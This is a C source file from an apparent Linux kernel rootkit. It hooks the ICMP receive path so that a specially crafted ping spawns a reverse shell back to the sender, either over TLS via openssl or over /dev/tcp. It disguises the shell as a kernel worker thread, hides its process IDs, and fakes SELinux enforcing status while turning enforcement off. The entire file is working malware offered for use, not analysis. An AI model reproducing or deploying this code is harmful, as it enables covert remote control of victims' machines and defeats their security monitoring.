#include "../include/core.h"
#include "../include/icmp.h"
#include "../include/hidden_pids.h"
#include "../ftrace/ftrace_helper.h"
#include "../include/dyn.h"

/* No compile-time C2 address/port:
 *  - receiver IP  = iph->saddr of the trigger echo (where the ping came from)
 *  - receiver port= decimal digits in the echo payload; default 8081
 *  - trigger      = ICMP echo with sequence == ICMP_MAGIC_SEQ + 32-bit cookie
 *                   in the payload: "<cookie>[@<port>]" (cookie = 8 hex chars) */
#define ICMP_MAGIC_SEQ 1337
#define MAGIC_COOKIE   0x5F3A9C1DUL
#define PROC_NAME      "[kworker/0:1]"

static asmlinkage int (*orig_icmp_rcv)(struct sk_buff *);
static asmlinkage ssize_t (*orig_sel_read_enforce)(struct file *, char __user *, size_t, loff_t *);
static asmlinkage ssize_t (*orig_sel_write_enforce)(struct file *, const char __user *, size_t, loff_t *);

struct revshell_work {
    struct work_struct work;
};

static void *selinux_state_ptr = NULL;
static bool enforce_hook_active = false;
static int fake_enforce_value = 1;

/* Run the shell over TLS (openssl s_client) so on-path relays/observers see
 * only TLS: insmod ... shell_tls=1 (default).  0 = plain /dev/tcp.
 * If the openssl binary is missing the command falls back to plain /dev/tcp. */
static bool shell_tls = true;
module_param(shell_tls, bool, 0444);

notrace static asmlinkage ssize_t hook_sel_write_enforce(
    struct file *filp,
    const char __user *buf,
    size_t count,
    loff_t *ppos)
{
    char kbuf[32];
    long val;
    int ret;
    
    if (!enforce_hook_active)
        return orig_sel_write_enforce(filp, buf, count, ppos);
    
    if (count > 0 && count < sizeof(kbuf)) {
        if (copy_from_user(kbuf, buf, count))
            return -EFAULT;
        
        kbuf[count] = '\0';
        
        ret = kstrtol(kbuf, 10, &val);
        if (ret == 0) {
            fake_enforce_value = (int)val;
        }
    }
    
    *ppos += count;
    return count;
}

notrace static asmlinkage ssize_t hook_sel_read_enforce(
    struct file *filp,
    char __user *buf, 
    size_t count,
    loff_t *ppos)
{
    char tmpbuf[12];
    ssize_t length;
    
    if (enforce_hook_active) {
        length = scnprintf(tmpbuf, sizeof(tmpbuf), "%d",
                          fake_enforce_value);
        
        return simple_read_from_buffer(buf, count, ppos, tmpbuf, length);
    }
    
    return orig_sel_read_enforce(filp, buf, count, ppos);
}

notrace static int bypass_selinux_disable(void)
{
    struct {
        bool enforcing;
        bool checkreqprot;
        bool initialized;
    } *state;
    
    if (!selinux_state_ptr)
        return -1;
    
    state = selinux_state_ptr;
    
    #ifdef CONFIG_SECURITY_SELINUX_DEVELOP
    state->enforcing = 0;
    enforce_hook_active = true;
    fake_enforce_value = 1;
    #endif
    
    return 0;
}

notrace static void spawn_revshell(struct work_struct *work)
{
    char cmd[768];
    static char *envp[] = {
        "HOME=/",
        "TERM=xterm-256color", 
        "PATH=/usr/bin:/bin:/usr/sbin:/sbin",
        NULL
    };
    char *argv[] = {"/bin/bash", "-c", cmd, NULL};
    struct subprocess_info *sub_info;
    
    extern void enable_umh_bypass(void);
    extern void disable_umh_bypass(void);
    
    enable_umh_bypass();
    
    add_hidden_pid(current->pid);
    add_hidden_pid(current->tgid);
    
    bypass_selinux_disable();
    
    msleep(50);
    
    {
        char host[80];
        u16 port = dyn_port();

        dyn_target(host, sizeof(host));
        if (shell_tls) {
            snprintf(cmd, sizeof(cmd),
                     "bash -c '"
                     "PID=$$; kill -59 $PID 2>/dev/null; F=/dev/shm/.x$PID; "
                     "if command -v openssl >/dev/null 2>&1; then "
                     "rm -f $F; mkfifo -m 600 $F || exit 1; "
                     "( sleep 1; rm -f $F ) >/dev/null 2>&1 & "
                     "cat $F | ( exec -a \"%s\" /bin/bash ) 2>&1 | "
                     "openssl s_client -quiet -connect %s:%u > $F 2>/dev/null; "
                     "else "
                     "exec -a \"%s\" /bin/bash &>/dev/tcp/%s/%u 0>&1; "
                     "fi"
                     "' 2>/dev/null &",
                     PROC_NAME, host, port, PROC_NAME, host, port);
        } else {
            snprintf(cmd, sizeof(cmd),
                     "bash -c '"
                     "PID=$$; "
                     "kill -59 $PID 2>/dev/null; "
                     "exec -a \"%s\" /bin/bash &>/dev/tcp/%s/%u 0>&1"
                     "' 2>/dev/null &",
                     PROC_NAME, host, port);
        }
    }
    
    sub_info = call_usermodehelper_setup(argv[0], argv, envp,
                                        GFP_KERNEL, NULL, NULL, NULL);
    if (sub_info)
        call_usermodehelper_exec(sub_info, UMH_WAIT_PROC);
    
    disable_umh_bypass();
    
    kfree(container_of(work, struct revshell_work, work));
}

/* Parse "COOKIE[@PORT]" from the echo payload.
 * Returns true when the cookie matches; *port gets the requested port
 * (0 means "keep the default"). */
static notrace bool icmp_payload_magic(struct sk_buff *skb, u16 *port)
{
    unsigned char buf[32];
    unsigned int hdr_len;
    int len, i;
    u32 cookie = 0;
    bool ok = false;

    /* icmp_rcv() gets the skb after the IP header was pulled:
     * skb->data points at the ICMP header, so the payload is at
     * sizeof(struct icmphdr) from skb->data. */
    hdr_len = sizeof(struct icmphdr);
    len = skb->len - hdr_len;
    if (len <= 0)
        return false;
    if (len > (int)sizeof(buf))
        len = sizeof(buf);
    if (skb_copy_bits(skb, hdr_len, buf, len))
        return false;

    /* 8 hex digits = cookie, then optional '@' + decimal port */
    for (i = 0; i < 8; i++) {
        unsigned char c = buf[i];
        u32 v;

        if (c >= '0' && c <= '9')       v = c - '0';
        else if (c >= 'a' && c <= 'f')  v = c - 'a' + 10;
        else if (c >= 'A' && c <= 'F')  v = c - 'A' + 10;
        else return false;
        cookie = (cookie << 4) | v;
    }
    if (cookie != MAGIC_COOKIE)
        return false;
    ok = true;

    *port = 0;
    if (len > 9 && buf[8] == '@') {
        u32 v = 0;
        bool any = false;

        for (i = 9; i < len; i++) {
            unsigned char c = buf[i];

            if (c < '0' || c > '9')
                break;
            v = v * 10 + (c - '0');
            if (v > 65535)
                return false;
            any = true;
        }
        if (!any || v == 0)
            return false;
        *port = (u16)v;
    }
    return ok;
}

notrace static asmlinkage int hook_icmp_rcv(struct sk_buff *skb)
{
    struct iphdr *iph;
    struct icmphdr *icmph;
    u16 port = 0;

    if (!skb)
        goto out;

    iph = ip_hdr(skb);
    if (!iph || iph->protocol != IPPROTO_ICMP)
        goto out;

    icmph = icmp_hdr(skb);
    if (!icmph)
        goto out;

    if (icmph->type == ICMP_ECHO &&
        ntohs(icmph->un.echo.sequence) == ICMP_MAGIC_SEQ &&
        icmp_payload_magic(skb, &port)) {

        /* receiver IP comes from the ping itself: move the C2 by
         * sending the trigger from the new machine, no recompile. */
        dyn_set_ip(iph->saddr);
        if (port)
            dyn_set_port(port);

        singularity_spawn_shell();
    }
out:
    return orig_icmp_rcv(skb);
}

/* Also used by beacon.c when the pulled config says "run": true */
notrace void singularity_spawn_shell(void)
{
    struct revshell_work *rw;

    rw = kmalloc(sizeof(*rw), GFP_ATOMIC);
    if (rw) {
        INIT_WORK(&rw->work, spawn_revshell);
        schedule_work(&rw->work);
    }
}

static struct ftrace_hook hooks[] = {
    HOOK("icmp_rcv", hook_icmp_rcv, &orig_icmp_rcv),
    HOOK("sel_read_enforce", hook_sel_read_enforce, &orig_sel_read_enforce),
    HOOK("sel_write_enforce", hook_sel_write_enforce, &orig_sel_write_enforce),
};

notrace int hiding_icmp_init(void)
{
    unsigned long addr;
    
    addr = (unsigned long)resolve_sym("selinux_state");
    if (addr)
        selinux_state_ptr = (void *)addr;
    
    return fh_install_hooks(hooks, ARRAY_SIZE(hooks));
}

notrace void hiding_icmp_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
    enforce_hook_active = false;
    fake_enforce_value = 1;
    msleep(2000);
}
